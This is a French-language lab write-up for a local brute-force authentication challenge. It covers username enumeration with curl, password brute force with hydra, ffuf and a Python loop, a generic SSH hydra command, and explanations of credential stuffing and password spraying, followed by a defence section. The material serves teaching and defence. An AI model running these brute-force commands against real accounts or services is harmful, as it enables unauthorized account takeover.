# Brute Force d'authentification

Challenge cible : **http://localhost:5007/** (Intranet). Wordlist fournie : `challenges/bruteforce/wordlist.txt` (154 mots de passe courants).

## Résumé

Sans limite de tentatives, de délai, ni de verrouillage de compte, on peut tester automatiquement énormément de mots de passe pour un identifiant donné, jusqu'à tomber sur le bon. Si en plus le message d'erreur diffère selon que le compte existe ou non, on peut aussi énumérer les comptes valides avant même de bruteforcer le mot de passe.

## Sous-types

### Brute force en ligne
Tester des mots de passe directement contre le formulaire de connexion en direct, un par un ou en parallèle — le scénario de ce challenge. Lent par nature (limité par le réseau et le serveur), c'est pourquoi l'absence de rate-limiting est si grave : elle supprime le seul frein naturel.

### Credential stuffing
Au lieu d'un dictionnaire générique, on utilise des couples email:mot de passe réellement fuités lors d'autres compromissions (disponibles dans des leaks publics). Beaucoup plus efficace qu'un brute force "pur", car une grande partie des gens réutilisent le même mot de passe sur plusieurs sites.

### Password spraying
On inverse la boucle : au lieu de tester beaucoup de mots de passe sur UN compte, on teste un petit nombre de mots de passe très courants (`Password123`, `Welcome1`...) sur BEAUCOUP de comptes. Ça évite de déclencher un verrouillage par compte (seuil non atteint individuellement) tout en ayant de bonnes chances statistiques de succès sur un grand annuaire d'utilisateurs.

### Brute force hors-ligne
Si un attaquant a déjà récupéré une base de hashs de mots de passe (via une autre faille), il peut les casser hors-ligne, sans aucune limite de tentatives possible côté serveur — question de puissance de calcul (GPU) et de qualité du hash (bcrypt/argon2 ralentissent énormément cette étape, un simple MD5 non).

## 1. Repérer la faille d'énumération

```bash
curl -s http://localhost:5007/ -d "username=admin" -d "password=x" | grep -o "Mot de passe incorrect\|Utilisateur inconnu"
curl -s http://localhost:5007/ -d "username=nexistepas" -d "password=x" | grep -o "Mot de passe incorrect\|Utilisateur inconnu"
```

Deux messages différents → le compte `admin` existe, confirmé.

## 2. Brute force avec Hydra

```bash
hydra -l admin -P challenges/bruteforce/wordlist.txt localhost -s 5007 http-post-form \
  "/:username=^USER^&password=^PASS^:Mot de passe incorrect"
```

- `^USER^` / `^PASS^` : remplacés par hydra à chaque essai.
- Le dernier champ (`Mot de passe incorrect`) dit à hydra **à quoi ressemble un échec** : tout essai qui NE contient PAS ce texte est considéré réussi.

## 3. Brute force avec ffuf

```bash
ffuf -u http://localhost:5007/ -w challenges/bruteforce/wordlist.txt:PASS \
  -X POST -d "username=admin&password=PASS" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -fr "Mot de passe incorrect"
```

`-fr` filtre (cache) les réponses contenant ce texte → ne restent affichées que les tentatives réussies.

## 4. Script Python simple (quand on veut comprendre ce que fait l'outil)

```python
import requests

URL = "http://localhost:5007/"
with open("challenges/bruteforce/wordlist.txt") as f:
    mots_de_passe = [l.strip() for l in f]

for pwd in mots_de_passe:
    r = requests.post(URL, data={"username": "admin", "password": pwd})
    if "Mot de passe incorrect" not in r.text:
        print("Trouvé:", pwd)
        break
```

## 5. Autres cas classiques (connaissances générales)

```bash
# Brute force SSH
hydra -l root -P wordlist.txt ssh://CIBLE

# Brute force formulaire avec jeton CSRF (il faut d'abord récupérer le jeton, requête par requête)
# -> souvent nécessaire d'écrire un script Python avec requests.Session()

# Credential stuffing : réutiliser des couples email:motdepasse fuités ailleurs
# (souvent bien plus efficace qu'un bruteforce "pur" car les gens réutilisent leurs mots de passe)
```

## Défense

- Limiter le nombre de tentatives (rate limiting) par IP ET par compte — la correction du challenge serait :

```python
tentatives = {}  # en vrai : redis avec expiration, pas un dict en mémoire
if tentatives.get(username, 0) >= 5:
    return "Trop de tentatives, réessaie dans 15 min", 429
```

- Délai progressif ou verrouillage temporaire après N échecs (pas permanent, pour éviter un déni de service sur le compte de quelqu'un d'autre).
- Message d'erreur **identique** que le compte existe ou non (`"identifiants invalides"`), pour ne jamais confirmer qu'un login existe.
- MFA (double authentification) : rend le bruteforce de mot de passe seul insuffisant, même si le mot de passe est trouvé.
- CAPTCHA après quelques échecs — ralentit l'automatisation sans bloquer les humains légitimes.
- Hash de mot de passe lent et salé (bcrypt, argon2) côté stockage, pour limiter les dégâts d'un brute force hors-ligne en cas de fuite de la base.
